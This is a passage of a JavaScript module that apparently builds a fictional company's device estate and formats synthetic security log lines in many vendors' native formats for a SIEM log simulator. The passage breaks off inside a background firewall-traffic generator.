/**
 * seclog-estate — the organisation ./generate_seclogs and the Log Simulator
 * page pretend to be: a mid-size company ("Corp", corp.example) running the
 * products such a company runs, each one a device with its own log source.
 *
 *   network    Palo Alto PA-3220 (perimeter, GlobalProtect), FortiGate 100F
 *              (branch, SSL-VPN), Cisco ASA 5516-X (DMZ, AnyConnect), Check
 *              Point Quantum (data centre), Suricata IDS, Zscaler Internet
 *              Access, Cisco Umbrella DNS, Cloudflare WAF
 *   endpoint   CrowdStrike Falcon (workstations), Microsoft Defender for
 *              Endpoint (servers), Sysmon + Windows Security via NXLog
 *   identity   Active Directory domain controllers, Okta, Microsoft Entra ID,
 *              Duo Security
 *   email      Microsoft 365 (Exchange Online, SharePoint), Proofpoint TAP
 *   servers    Ubuntu/RHEL (OpenSSH, sudo, nginx), Microsoft SQL Server,
 *              VMware vCenter
 *   cloud      AWS CloudTrail, AWS GuardDuty
 *
 * Every line is written in that product's own format — PAN-OS CSV, FortiOS
 * key=value, %ASA- messages, Check Point log exporter, Suricata EVE, the
 * Falcon streaming API, the Office 365 Management Activity API, NXLog JSON —
 * framed with a syslog header naming its device, the way a collector relays
 * it. Each one is checked against ExSIEM's own vendor parser by
 * tests/generated-estate-speaks-each-vendors-format.test.ts.
 *
 * The attack campaigns are chains a SOC actually sees, built from these
 * products' records — phishing to mailbox takeover, ransomware, password
 * spray, a cloud account takeover — so they fire the shipped detection rules
 * that name these products and, through them, the shipped SOAR playbooks.
 *
 * All outside addresses are RFC 5737 documentation addresses and every
 * domain is under .example or a deliberately fake one, so nothing generated
 * can be attributed to a real host or company.
 */
import {
  now, framed, rnd, ri, pick, chance, externalIp, hexHash, IOC_POOL, badIp, badDomain, badHash,
} from "./seclog-core.mjs";

// ── Time formats ──────────────────────────────────────────────────────────────
const MON = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"];
const p2 = (n) => String(n).padStart(2, "0");
/** RFC 3164 time, local — what a BSD syslog sender writes and the receiver reads as local. */
const bsdTime = (d) => `${MON[d.getMonth()]} ${String(d.getDate()).padStart(2, " ")} ${p2(d.getHours())}:${p2(d.getMinutes())}:${p2(d.getSeconds())}`;
const iso = (d) => d.toISOString();
const isoS = (d) => d.toISOString().replace(/\.\d{3}Z$/, "Z");
const ymdT = (d, sep = "-") => `${d.getUTCFullYear()}${sep}${p2(d.getUTCMonth() + 1)}${sep}${p2(d.getUTCDate())} ${p2(d.getUTCHours())}:${p2(d.getUTCMinutes())}:${p2(d.getUTCSeconds())}`;
const clf = (d) => `${p2(d.getUTCDate())}/${MON[d.getUTCMonth()]}/${d.getUTCFullYear()}:${p2(d.getUTCHours())}:${p2(d.getUTCMinutes())}:${p2(d.getUTCSeconds())} +0000`;
const epoch = (d) => Math.floor(d.getTime() / 1000);

// ── Framing ───────────────────────────────────────────────────────────────────
// Each line is exactly one of these calls, made after its body is built, so
// body and header read the same now(); framed() then moves a campaign's clock.
/** RFC 3164: <PRI>Mmm dd hh:mm:ss host msg */
const bsd = (pri, host, msg) => { const l = `<${pri}>${bsdTime(now())} ${host} ${msg}`; framed(); return l; };
/** RFC 5424: <PRI>1 time host app procid msgid - msg */
const ietf = (pri, host, app, msg, procid = "-") => { const l = `<${pri}>1 ${iso(now())} ${host} ${app} ${procid} - - ${msg}`; framed(); return l; };
const json = (pri, host, app, obj) => ietf(pri, host, app, JSON.stringify(obj));

// ── The organisation ──────────────────────────────────────────────────────────
const DOMAIN = "CORP";
const MAIL = "corp.example";
// About 240 staff: a dozen with fixed roles the campaigns use (the CEO, the IT
// admins, Finance), the rest made up from common names in a fixed order — so
// at a soak's 20–100 events a second no one person looks like a bulk
// downloader, and the same run always has the same people.
const NAMED = [
  ["jsmith", "Jane Smith", "Finance"], ["mgarcia", "Miguel Garcia", "Finance"],
  ["achen", "Amy Chen", "Engineering"], ["rpatel", "Raj Patel", "Engineering"],
  ["kwilson", "Kate Wilson", "Sales"], ["dmurphy", "Dan Murphy", "Sales"],
  ["tnguyen", "Thanh Nguyen", "HR"], ["bfoster", "Beth Foster", "Legal"],
  ["lokafor", "Lola Okafor", "IT"], ["cmendes", "Carlos Mendes", "IT"],
  ["sbrooks", "Sam Brooks", "Marketing"], ["eklein", "Eva Klein", "Executive"],
];
const FIRST = ["Alex", "Blake", "Casey", "Dana", "Eli", "Fran", "Gale", "Hana", "Ira", "Jo", "Kai", "Lee", "Max", "Noa", "Oli", "Pat",
  "Quinn", "Ray", "Sky", "Tess", "Uma", "Val", "Wren", "Yuri", "Zoe", "Ari", "Bo", "Cy", "Dee", "Emi"];
const LAST = ["Adams", "Baker", "Cole", "Diaz", "Evans", "Ford", "Gray", "Hill", "Ito", "James", "Khan", "Lopez", "Moore", "Nash",
  "Ortiz", "Price", "Reed", "Shaw", "Tran", "Vega", "Ward", "Young", "Zhou", "Bell", "Cruz", "Dunn", "Ellis", "Frost"];
const DEPTS = ["Engineering", "Engineering", "Sales", "Sales", "Operations", "Support", "Finance", "Marketing", "HR", "Legal", "IT"];
const made = [];
for (let i = 0; made.length < 228; i++) {
  const f = FIRST[i % FIRST.length], l = LAST[(i * 7 + Math.floor(i / FIRST.length)) % LAST.length];
  const u = `${f[0]}${l}`.toLowerCase() + (i >= FIRST.length * LAST.length / 4 ? String(i) : "");
  if (!made.some((m) => m[0] === u) && !NAMED.some((m) => m[0] === u)) made.push([u, `${f} ${l}`, DEPTS[i % DEPTS.length]]);
}
const PEOPLE = [...NAMED, ...made].map(([u, name, dept]) => ({ u, name, dept, mail: `${u}@${MAIL}` }));
const EXEC = PEOPLE.find((p) => p.dept === "Executive");
const SERVICE = ["svc_backup", "svc_sql", "svc_deploy", "svc_veeam"];
const person = () => pick(PEOPLE);

/** Address plan: HQ workstations 10.10.1.0/24, servers 10.20.0.0/24, DMZ 10.30.0.0/24, branch 10.40.0.0/24, VPN pool 10.8.0.0/24. */
const NET = {
  wks: () => `10.10.1.${ri(20, 220)}`, srv: () => `10.20.0.${ri(20, 90)}`, dmz: () => `10.30.0.${ri(10, 40)}`,
  branch: () => `10.40.0.${ri(20, 200)}`, vpn: () => `10.8.0.${ri(10, 250)}`,
  dc: () => pick(["10.20.0.10", "10.20.0.11"]), egress: "198.51.100.2",
};
const COUNTRIES = [["United States", "US", "Chicago"], ["United States", "US", "Austin"], ["Canada", "CA", "Toronto"]];
const HOSTILE = [["Russia", "RU", "Moscow"], ["Romania", "RO", "Bucharest"], ["Nigeria", "NG", "Lagos"], ["Vietnam", "VN", "Hanoi"], ["Brazil", "BR", "Sao Paulo"]];
const SAAS = ["outlook.office365.com", "login.microsoftonline.com", "corp.sharepoint.example", "api.github.com",
  "slack.example", "zoom.example", "salesforce.example", "update.microsoft.com", "s3.amazonaws.com"];

// ── Devices ───────────────────────────────────────────────────────────────────
// name: the hostname every one of its lines carries, and its Log Sources name.
// product: what Log Sources says it is.
const WKS = Array.from({ length: 8 }, (_, i) => `wks-${String(i + 101).padStart(4, "0")}`);
const D = (name, product, group) => ({ name, product, group });
export const ESTATE = [
  D("pa-edge-01", "Palo Alto Networks PA-3220 firewall (PAN-OS)", "network"),
  D("fgt-branch-01", "Fortinet FortiGate 100F firewall (FortiOS)", "network"),
  D("asa-dmz-01", "Cisco ASA 5516-X firewall", "network"),
  D("cp-core-01", "Check Point Quantum 6200 firewall", "network"),
  D("suricata-01", "Suricata IDS", "network"),
  D("zscaler", "Zscaler Internet Access web proxy", "network"),
  D("umbrella", "Cisco Umbrella DNS security", "network"),
  D("cloudflare", "Cloudflare WAF", "network"),
  D("crowdstrike", "CrowdStrike Falcon EDR", "endpoint"),
  D("defender-xdr", "Microsoft Defender for Endpoint", "endpoint"),
  D("dc-01", "Windows Server 2022 domain controller", "windows"),
  D("dc-02", "Windows Server 2022 domain controller", "windows"),
  D("file-01", "Windows Server 2022 file server", "windows"),
  D("db-01", "Microsoft SQL Server 2022", "windows"),
  ...WKS.map((w) => D(w, "Windows 11 workstation (Sysmon)", "windows")),
  D("web-01", "Ubuntu 22.04 web server (nginx)", "linux"),
  D("web-02", "Ubuntu 22.04 web server (nginx)", "linux"),
  D("app-01", "RHEL 9 application server", "linux"),
  D("jump-01", "Ubuntu 22.04 bastion host", "linux"),
  D("okta", "Okta Workforce Identity", "identity"),
  D("entra-id", "Microsoft Entra ID", "identity"),
  D("duo", "Duo Security MFA", "identity"),
  D("m365", "Microsoft 365 (Exchange Online, SharePoint)", "email"),
  D("proofpoint", "Proofpoint TAP email security", "email"),
  D("cloudtrail", "AWS CloudTrail", "cloud"),
  D("guardduty", "AWS GuardDuty", "cloud"),
  D("vcenter-01", "VMware vCenter Server 8", "infra"),
];
const DC = ["dc-01", "dc-02"];
const WEB = ["web-01", "web-02"];
const LINUX = ["web-01", "web-02", "app-01", "jump-01"];
const SERVERS = ["file-01", "db-01", "dc-01", "dc-02"];   // the Windows servers

// ── Palo Alto Networks PAN-OS ─────────────────────────────────────────────────
const PAN_SERIAL = "013201004567";
let panSeq = 7_340_000_000;
const seq = () => String(panSeq += ri(1, 40));
const PAN_HOST = "pa-edge-01";
function panTraffic({ src, dst, sport = ri(30000, 64000), dport, app = "ssl", action = "allow", subtype = "end",
  rule = "allow-outbound-web", user = "", from = "trust", to = "untrust", bytesOut = ri(400, 9000), bytesIn = ri(800, 60000),
  category = "computer-and-internet-info", srcloc = "10.0.0.0-10.255.255.255", dstloc = "United States", reason = "tcp-fin", proto = "tcp" }) {
  const t = ymdT(now(), "/");
  const pk = ri(4, 60);
  const f = ["1", t, PAN_SERIAL, "TRAFFIC", subtype, "2561", t, src, dst, action === "allow" ? NET.egress : "0.0.0.0", action === "allow" ? dst : "0.0.0.0",
    rule, user, "", app, "vsys1", from, to, "ethernet1/2", action === "allow" ? "ethernet1/1" : "", "Log-Forward-SIEM", t, String(ri(10000, 999999)), "1",
    String(sport), String(dport), action === "allow" ? String(ri(20000, 60000)) : "0", action === "allow" ? String(dport) : "0", "0x400019", proto, action,
    String(bytesOut + bytesIn), String(bytesOut), String(bytesIn), String(pk), t, String(ri(0, 120)), category, "0", seq(), "0x8000000000000000",
    srcloc, dstloc, "0", String(Math.ceil(pk / 2)), String(Math.floor(pk / 2)), action === "allow" ? reason : "policy-deny", "0", "0", "0", "0", "", PAN_HOST,
    "from-policy", "", "", "0", "", "0", "", "N/A", "0", "0", "0", "0"];
  return bsd(14, PAN_HOST, f.join(","));
}
function panThreat({ src, dst, dport = 443, subtype = "vulnerability", threat, severity = "critical", action = "reset-both", url = "",
  app = "web-browsing", from = "untrust", to = "dmz", category = "code-execution", srcloc = "Romania", dstloc = "United States", direction = "client-to-server" }) {
  const t = ymdT(now(), "/");
  const f = ["1", t, PAN_SERIAL, "THREAT", subtype, "2561", t, src, dst, src, dst, "allow-web-in", "", "", app, "vsys1", from, to,
    "ethernet1/1", "ethernet1/3", "Log-Forward-SIEM", t, String(ri(10000, 999999)), "1", String(ri(30000, 64000)), String(dport), "0", "0", "0x402000", "tcp", action,
    `"${url}"`, threat, "any", severity, direction, seq(), "0x8000000000000000", srcloc, dstloc, "0", "", "0", "", "", "0", "", "", "", "", "", "", "",
    "0", "0", "0", "0", "0", "", PAN_HOST, "", "", "", "", "0", "", "0", "", "N/A", category, `AppThreat-8850-${ri(7000, 9000)}`, "0x0", "0", "4294967295"];
  return bsd(14, PAN_HOST, f.join(","));
}
function panGlobalProtect({ user, src, status = "success", stage = "login", reason = "", country = "US" }) {
  const t = ymdT(now(), "/");
  const f = ["1", t, PAN_SERIAL, "GLOBALPROTECT", "0", "2561", t, "vsys1", stage === "login" ? "gateway-auth" : "portal-prelogin", stage, "SAML", "", `${DOMAIN.toLowerCase()}\\${user}`,
    country, "", src, "0.0.0.0", status === "success" ? NET.vpn() : "0.0.0.0", "0.0.0.0", "", "", "", "Windows", "Microsoft Windows 11 Pro", "1", "", "", "", status, "", status === "success" ? "" : reason,
    "", "", seq(), "0x8000000000000000", t, "", "", "", "GP-Gateway", "1", "", "", PAN_HOST];
  return bsd(14, PAN_HOST, f.join(","));
}

// ── Fortinet FortiGate (FortiOS) ──────────────────────────────────────────────
const FGT = "fgt-branch-01";
function fortiHead(logid, type, subtype, level) {
  const d = now();
  return `date=${ymdT(d).slice(0, 10)} time=${ymdT(d).slice(11)} devname="${FGT}" devid="FG100FTK21004567" eventtime=${d.getTime()}000000 tz="+0000" logid="${logid}" type="${type}" subtype="${subtype}" level="${level}" vd="root"`;
}
function fortiTraffic({ src, dst, dport, action = "accept", service = "HTTPS", app = "" }) {
  const deny = action === "deny";
  return bsd(deny ? 188 : 189, FGT, `${fortiHead("0000000013", "traffic", "forward", deny ? "warning" : "notice")} srcip=${src} srcport=${ri(30000, 64000)} srcintf="${src.startsWith("10.") ? "lan" : "wan1"}" srcintfrole="${src.startsWith("10.") ? "lan" : "wan"}" dstip=${dst} dstport=${dport} dstintf="${dst.startsWith("10.") ? "lan" : "wan1"}" dstintfrole="${dst.startsWith("10.") ? "lan" : "wan"}" sessionid=${ri(100000, 999999)} proto=6 action="${action}" policyid=${deny ? 0 : ri(2, 30)} policytype="policy" service="${service}" trandisp="${deny ? "noop" : "snat"}" duration=${deny ? 0 : ri(1, 300)} sentbyte=${deny ? 0 : ri(300, 9000)} rcvdbyte=${deny ? 0 : ri(800, 90000)} sentpkt=${deny ? 0 : ri(3, 60)}${app ? ` app="${app}"` : ""} appcat="unscanned"`);
}
function fortiIps({ src, dst, attack, severity = "critical", action = "dropped", ref = "" }) {
  return bsd(185, FGT, `${fortiHead("0419016384", "utm", "ips", "alert")} eventtype="signature" severity="${severity}" srcip=${src} srcport=${ri(30000, 64000)} dstip=${dst} dstport=443 srcintf="wan1" dstintf="lan" sessionid=${ri(100000, 999999)} action="${action}" proto=6 service="HTTPS" attack="${attack}" attackid=${ri(10000, 60000)} ref="${ref}" incidentserialno=${ri(1e8, 9e8)} msg="applications3: ${attack}"`);
}
function fortiVpnLogin({ user, src, ok = true }) {
  return bsd(ok ? 189 : 188, FGT, `${fortiHead(ok ? "0101039947" : "0101039426", "event", "vpn", ok ? "information" : "alert")} logdesc="${ok ? "SSL VPN tunnel up" : "SSL VPN login fail"}" action="${ok ? "tunnel-up" : "ssl-login-fail"}" tunneltype="ssl-web" remip=${src} user="${user}" group="SSLVPN-Users" dst_host="N/A" reason="${ok ? "N/A" : "sslvpn_login_permission_denied"}" msg="${ok ? "SSL tunnel established" : "SSL user failed to logged in"}"`);
}

// ── Cisco ASA ─────────────────────────────────────────────────────────────────
const ASA = "asa-dmz-01";
const asa = (sev, id, msg) => bsd(160 + sev, ASA, `%ASA-${sev}-${id}: ${msg}`);
const asaDeny = (src, dst, dport, proto = "tcp") => asa(4, 106023, `Deny ${proto} src outside:${src}/${ri(30000, 64000)} dst dmz:${dst}/${dport} by access-group "outside_access_in" [0x0, 0x0]`);
const asaBuilt = (src, dst, dport) => asa(6, 302013, `Built inbound TCP connection ${ri(1e6, 9e6)} for outside:${src}/${ri(30000, 64000)} (${src}/${ri(30000, 64000)}) to dmz:${dst}/${dport} (${dst}/${dport})`);
const asaVpnOk = (user, src) => asa(6, 722051, `Group <AnyConnect-Users> User <${user}> IP <${src}> IPv4 Address <${NET.vpn()}> IPv6 address <::> assigned to session`);
const asaVpnFail = (user, src) => asa(6, 113015, `AAA user authentication Rejected : reason = AAA failure : server = 10.20.0.15 : user = ${user} : user IP = ${src}`);

// ── Check Point (log exporter) ────────────────────────────────────────────────
function checkpoint({ src, dst, service, action = "Accept", rule = "DC services" }) {
  return ietf(134, "cp-core-01", "CheckPoint", `[action:"${action}"; flags:"${action === "Drop" ? 400644 : 411908}"; ifdir:"inbound"; ifname:"eth1"; loguid:"{0x${hexHash(8)},0x1,0x101010a,0xc0000001}"; origin:"10.20.0.2"; sequencenum:"${ri(1, 999)}"; time:"${epoch(now())}"; version:"5"; dst:"${dst}"; rule_action:"${action}"; rule_name:"${rule}"; product:"VPN-1 & FireWall-1"; proto:"6"; s_port:"${ri(30000, 64000)}"; service:"${service}"; src:"${src}"; ]`, String(ri(1000, 30000)));
}

// ── Suricata (EVE JSON) ───────────────────────────────────────────────────────
function suricata(o) {
  return json(134, "suricata-01", "suricata", { timestamp: iso(now()).replace("Z", "+0000"), flow_id: ri(1e15, 2.2e15), in_iface: "ens5", ...o });
}
const suricataAlert = (src, dst, dport, sid, signature, category, severity = 1, action = "allowed", app = "tls") =>
  suricata({ event_type: "alert", src_ip: src, src_port: ri(30000, 64000), dest_ip: dst, dest_port: dport, proto: "TCP",
    alert: { action, gid: 1, signature_id: sid, rev: ri(2, 9), signature, category, severity }, app_proto: app });

// ── Zscaler Internet Access (NSS web feed) ────────────────────────────────────
function zscalerWeb({ p, url, host, action = "Allowed", cat = "Professional Services", supercat = "Business and Economy", threat = "None", risk = 0, app = "General Browsing", reqsize = ri(300, 2000), respsize = ri(800, 90000), method = "GET" }) {
  return json(134, "zscaler", "zscaler-nss", { sourcetype: "zscalernss-web", event: {
    datetime: ymdT(now()), user: p.mail, department: p.dept, locationname: "HQ", cip: NET.wks(), sip: externalIp(),
    proto: "HTTPS", action, urlcategory: cat, urlsupercategory: supercat, url, hostname: host, requestmethod: method,
    respcode: action === "Allowed" ? "200" : "403", reqsize: String(reqsize), respsize: String(respsize),
    useragent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36",
    threatname: threat, riskscore: String(risk), appname: app } });
}

// ── Cisco Umbrella (DNS log) ──────────────────────────────────────────────────
function umbrella({ p, wks, domain, action = "Allowed", qtype = "1 (A)", cats = "Software/Technology,Business Services" }) {
  const q = (s) => `"${s}"`;
  return ietf(134, "umbrella", "umbrella-dns", [ymdT(now()), `${DOMAIN}\\${p.u}`, `${DOMAIN}\\${p.u},${wks}`, NET.wks(), NET.egress, action, qtype,
    action === "Allowed" ? "NOERROR" : "NXDOMAIN", `${domain}.`, cats, "AD Users", "AD Users,Roaming Computers", ""].map(q).join(","));
}

// ── Cloudflare (firewall events / HTTP requests via Logpush) ──────────────────
function cloudflare(o) {
  return json(134, "cloudflare", "cloudflare-logpush", { Datetime: isoS(now()), RayName: `${pick(["6", "7", "8"])}${pick(["a", "b", "c", "d", "e", "f"])}${hexHash(14)}`, ClientRequestHost: "shop.corp.example", ...o });
}

// ── CrowdStrike Falcon (streaming API) ────────────────────────────────────────
function falconDetection({ host, user, name, desc, sev = 4, file, cmd, sha = hexHash(64), tactic, technique, disposition = "Prevention, process killed.", path }) {
  return json(134, "crowdstrike", "falcon-siem-connector", {
    metadata: { customerIDString: "a1b2c3d4e5f60718", offset: ri(1e5, 9e6), eventType: "DetectionSummaryEvent", eventCreationTime: now().getTime(), version: "1.0" },
    event: { ProcessStartTime: epoch(now()) - ri(1, 30), ComputerName: host.toUpperCase(), UserName: user, DetectName: name, DetectDescription: desc,
      Severity: sev, SeverityName: ["", "Informational", "Low", "Medium", "High", "Critical"][sev], FileName: file,
      FilePath: path ?? `\\Device\\HarddiskVolume3\\Users\\${user}\\AppData\\Local\\Temp`, CommandLine: cmd, SHA256String: sha,
      MD5String: hexHash(32), LocalIP: NET.wks(), MachineDomain: DOMAIN, PatternDispositionDescription: disposition, Tactic: tactic, Technique: technique,
      FalconHostLink: `https://falcon.crowdstrike.example/activity/detections/detail/${hexHash(32)}` } });
}
function falconAudit(user, op) {
  return json(134, "crowdstrike", "falcon-siem-connector", {
    metadata: { customerIDString: "a1b2c3d4e5f60718", offset: ri(1e5, 9e6), eventType: "AuthActivityAuditEvent", eventCreationTime: now().getTime(), version: "1.0" },
    event: { UserId: `${user}@${MAIL}`, UserIp: NET.wks(), OperationName: op, ServiceName: "CrowdStrike Authentication", Success: true, UTCTimestamp: epoch(now()) } });
}

// ── Microsoft Defender for Endpoint (alerts API) ──────────────────────────────
function mdeAlert({ host, user, title, category, severity = "High", file, cmd, sha = hexHash(64), source = "WindowsDefenderAtp" }) {
  return json(134, "defender-xdr", "mde-alerts", { AlertId: `da${ri(1e14, 9e14)}_${ri(1e8, 9e8)}`, Title: title, Category: category, Severity: severity,
    Status: "New", DetectionSource: source, DeviceName: `${host}.${MAIL}`, DeviceId: hexHash(40), AccountName: user, FileName: file,
    ProcessCommandLine: cmd, SHA256: sha, AlertCreationTime: isoS(now()) });
}

// ── Windows Security + Sysmon, forwarded by NXLog as JSON ─────────────────────
// im_msvistalog sends the event's rendered text as `Message` next to the
// flattened EventData; the first line of it is what Event Viewer shows.
const WIN_MESSAGE = {
  1: "Process Create:", 3: "Network connection detected:", 10: "Process accessed:", 11: "File created:",
  1102: "The audit log was cleared.", 4624: "An account was successfully logged on.", 4625: "An account failed to log on.",
  4662: "An operation was performed on an object.", 4720: "A user account was created.",
  4728: "A member was added to a security-enabled global group.", 4768: "A Kerberos authentication ticket (TGT) was requested.",
  4769: "A Kerberos service ticket was requested.", 5140: "A network share object was accessed.",
  5145: "A network share object was checked to see whether client can be granted desired access.",
  7045: "A service was installed in the system.",
};
function nx(host, o) {
  const ok = o.EventID !== 4625;
  return json(134, host, "nxlog", { EventTime: ymdT(now()), Hostname: `${host}.${MAIL}`, Keywords: o.Channel === "Security" ? (ok ? "Audit Success" : "Audit Failure") : "Info",
    EventType: o.Channel === "Security" ? (ok ? "AUDIT_SUCCESS" : "AUDIT_FAILURE") : "INFO", ...o, Message: o.Message ?? WIN_MESSAGE[o.EventID] ?? "" });
}
const winSec = (host, id, o) => nx(host, { Channel: "Security", EventID: id, SourceName: "Microsoft-Windows-Security-Auditing", ...o });
const sysmon = (host, id, o) => nx(host, { Channel: "Microsoft-Windows-Sysmon/Operational", EventID: id, SourceName: "Microsoft-Windows-Sysmon", ...o });
const winProcess = (host, user, image, cmd, parent = "C:\\Windows\\explorer.exe") =>
  sysmon(host, 1, { Image: image, CommandLine: cmd, User: `${DOMAIN}\\${user}`, ParentImage: parent, IntegrityLevel: "Medium",
    Hashes: `SHA256=${hexHash(64).toUpperCase()}`, ProcessGuid: `{${hexHash(8)}-${hexHash(4)}-${hexHash(4)}-${hexHash(4)}-${hexHash(12)}}` });

// ── Linux ─────────────────────────────────────────────────────────────────────
const sshd = (host, msg, pri = 38) => bsd(pri, host, `sshd[${ri(1000, 65000)}]: ${msg}`);
const sudo = (host, user, cmd) => bsd(85, host, `sudo: ${user} : TTY=pts/${ri(0, 4)} ; PWD=/home/${user} ; USER=root ; COMMAND=${cmd}`);
const nginx = (host, src, method, path, code, bytes, ua, ref = "-") => bsd(190, host, `nginx: ${src} - - [${clf(now())}] "${method} ${path} HTTP/1.1" ${code} ${bytes} "${ref}" "${ua}"`);

// ── Okta System Log ───────────────────────────────────────────────────────────
function okta(eventType, p, { ip = externalIp(), result = "SUCCESS", reason, severity = "INFO", display, geo = pick(COUNTRIES), ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0", extra = {} } = {}) {
  return json(134, "okta", "okta-system-log", { uuid: `${hexHash(8)}-${hexHash(4)}-${hexHash(4)}-${hexHash(4)}-${hexHash(12)}`, published: iso(now()), eventType, version: "0", severity,
    displayMessage: display ?? eventType, actor: { id: `00u${hexHash(17)}`, type: "User", alternateId: p.mail, displayName: p.name },
    client: { userAgent: { rawUserAgent: ua, os: "Windows 10", browser: "CHROME" }, ipAddress: ip, geographicalContext: { city: geo[2], country: geo[0] } },
    outcome: reason ? { result, reason } : { result }, transaction: { type: "WEB", id: hexHash(20) }, ...extra });
}

// ── Microsoft Entra ID sign-in logs ───────────────────────────────────────────
function entraSignIn(p, { ip = externalIp(), errorCode = 0, failure, risk = "none", riskState = "none", geo = pick(COUNTRIES), app = "Office 365 Exchange Online", ua = "Mozilla/5.0" } = {}) {
  return json(134, "entra-id", "azure-signin", { time: iso(now()), category: "SignInLogs", tenantId: "4f1c2b3a-1111-4c2d-9e8f-123456789abc", operationName: "Sign-in activity",
    resultType: String(errorCode), properties: { userPrincipalName: p.mail, userDisplayName: p.name, appDisplayName: app, ipAddress: ip, clientAppUsed: "Browser", userAgent: ua,
      conditionalAccessStatus: errorCode ? "notApplied" : "success", status: failure ? { errorCode, failureReason: failure } : { errorCode },
      riskLevelDuringSignIn: risk, riskState, location: { city: geo[2], countryOrRegion: geo[1] } } });
}

// ── Duo Security authentication log ───────────────────────────────────────────
function duo(p, { result = "success", reason = "user_approved", factor = "duo_push", ip = externalIp(), geo = pick(COUNTRIES), app = "Corp VPN" } = {}) {
  return json(134, "duo", "duo-auth", { timestamp: epoch(now()), isotimestamp: iso(now()), txid: `${hexHash(8)}-${hexHash(4)}-${hexHash(4)}-${hexHash(4)}-${hexHash(12)}`,
    user: { name: p.u, key: `DU${hexHash(18).toUpperCase()}` }, application: { name: app, key: `DI${hexHash(18).toUpperCase()}` }, factor, result, reason,
    event_type: "authentication", access_device: { ip, location: { city: geo[2], country: geo[0] }, os: "Windows" }, auth_device: { name: "iPhone", ip: externalIp() } });
}

// ── Microsoft 365 (Office 365 Management Activity API) ────────────────────────
function m365(op, p, workload, extra = {}, ip = externalIp()) {
  return json(134, "m365", "o365-mgmt-api", { CreationTime: isoS(now()).slice(0, 19), Id: `${hexHash(8)}-${hexHash(4)}-${hexHash(4)}-${hexHash(4)}-${hexHash(12)}`, Operation: op,
    OrganizationId: "4f1c2b3a-1111-4c2d-9e8f-123456789abc", RecordType: workload === "Exchange" ? 1 : workload === "SharePoint" ? 6 : 15, ResultStatus: "Succeeded",
    UserKey: `1003${hexHash(12).toUpperCase()}`, UserType: 0, Version: 1, Workload: workload, ClientIP: ip, UserId: p.mail, ...extra });
}

function spFile(op, p, file, ip) {
  const site = `https://corp.sharepoint.example/sites/${p.dept.toLowerCase()}`;
  return m365(op, p, "SharePoint", { ObjectId: `${site}/Shared Documents/${file}`, SiteUrl: `${site}/`, SourceRelativeUrl: "Shared Documents",
    SourceFileName: file, SourceFileExtension: file.split(".").pop(), ItemType: "File", EventSource: "SharePoint",
    UserAgent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edg/131.0" }, ip);
}

// ── Proofpoint TAP (SIEM API, syslog) ─────────────────────────────────────────
const proofpoint = (kind, kv) => bsd(134, "proofpoint", `proofpointTAP: ${kind} ${Object.entries(kv).map(([k, v]) => `${k}=${typeof v === "number" ? v : `"${v}"`}`).join(" ")}`);

// ── AWS ───────────────────────────────────────────────────────────────────────
const AWS_ACCOUNT = "123456789012";
function cloudtrail(eventSource, eventName, { user = "deploy-bot", type = "IAMUser", ip = externalIp(), req = null, resp = null, extra = {}, ua = "aws-cli/2.17.0 Python/3.12" } = {}) {
  const identity = type === "Root"
    ? { type: "Root", principalId: AWS_ACCOUNT, arn: `arn:aws:iam::${AWS_ACCOUNT}:root`, accountId: AWS_ACCOUNT }
    : { type, principalId: `AIDA${hexHash(16).toUpperCase()}`, arn: `arn:aws:iam::${AWS_ACCOUNT}:user/${user}`, accountId: AWS_ACCOUNT, userName: user };
  return json(134, "cloudtrail", "aws-cloudtrail", { eventVersion: "1.09", userIdentity: identity, eventTime: isoS(now()), eventSource, eventName,
    awsRegion: "us-east-1", sourceIPAddress: ip, userAgent: ua, requestParameters: req, responseElements: resp, eventID: `${hexHash(8)}-${hexHash(4)}-${hexHash(4)}-${hexHash(4)}-${hexHash(12)}`,
    eventType: eventSource === "signin.amazonaws.com" ? "AwsConsoleSignIn" : "AwsApiCall", recipientAccountId: AWS_ACCOUNT, ...extra });
}
function guardduty(type, severity, title, description, resource = { resourceType: "Instance", instanceDetails: { instanceId: `i-0${hexHash(16)}` } }) {
  return json(134, "guardduty", "aws-guardduty", { schemaVersion: "2.0", accountId: AWS_ACCOUNT, region: "us-east-1", partition: "aws", id: hexHash(32),
    arn: `arn:aws:guardduty:us-east-1:${AWS_ACCOUNT}:detector/${hexHash(32)}/finding/${hexHash(32)}`, type, resource, severity,
    createdAt: iso(now()), updatedAt: iso(now()), title, description });
}

// ── SQL Server, vCenter ───────────────────────────────────────────────────────
const mssql = (kind, msg) => bsd(134, "db-01", `MSSQLSERVER: ${ymdT(now())}.${p2(ri(0, 99))} ${kind.padEnd(11)} ${msg}`);
const vcenter = (type, sev, user, msg) => ietf(134, "vcenter-01", "vpxd", `Event [${ri(1e6, 9e6)}] [1-1] [${iso(now())}] [vim.event.${type}] [${sev}] [${user}] [] [${ri(1e6, 9e6)}] [${msg}]`, String(ri(1000, 9999)));

// ══════════════════════════════════════════════════════════════════════════════
// Background traffic — one function per family, each returning one line.
// `ioc` asks for a known-bad indicator to be worked in, so IOC matching has
// something real to hit.
// ══════════════════════════════════════════════════════════════════════════════

function bgFirewall(ioc) {
  const dst = ioc ? badIp() : externalIp();
  const p = person();
  switch (ri(0, 5)) {
    case 0: case 1:
      return panTraffic({ src: NET.wks(), dst, dport: pick([443, 443, 443, 80, 53]), app: pick(["ssl", "web-browsing", "ms-office365", "dns"]),
        user: `${DOMAIN.toLowerCase()}\\${p.u}`, category: pick(["computer-and-internet-info", "business-and-economy", "web-based-email"]) });
    case 2:
      return chance(0.8) ? fortiTraffic({ src: NET.branch(), dst, dport: 443 }) : fortiTraffic({ src: externalIp(), dst: NET.branch(), dport: pick([23, 445, 3389]), action: "deny", service: "tcp" });
    case 3:
      return chance(0.6) ? asaBuilt(ioc ? badIp() : externalIp(), NET.dmz(), 443) : asaDeny(externalIp(), NET.dmz(), pick([22, 23, 445, 1433, 3389]));
    case 4:
      return checkpoint({ src: NET.wks(), dst: NET.srv(), service: pick(["445", "389", "88", "135", "1433"]) });
    default:
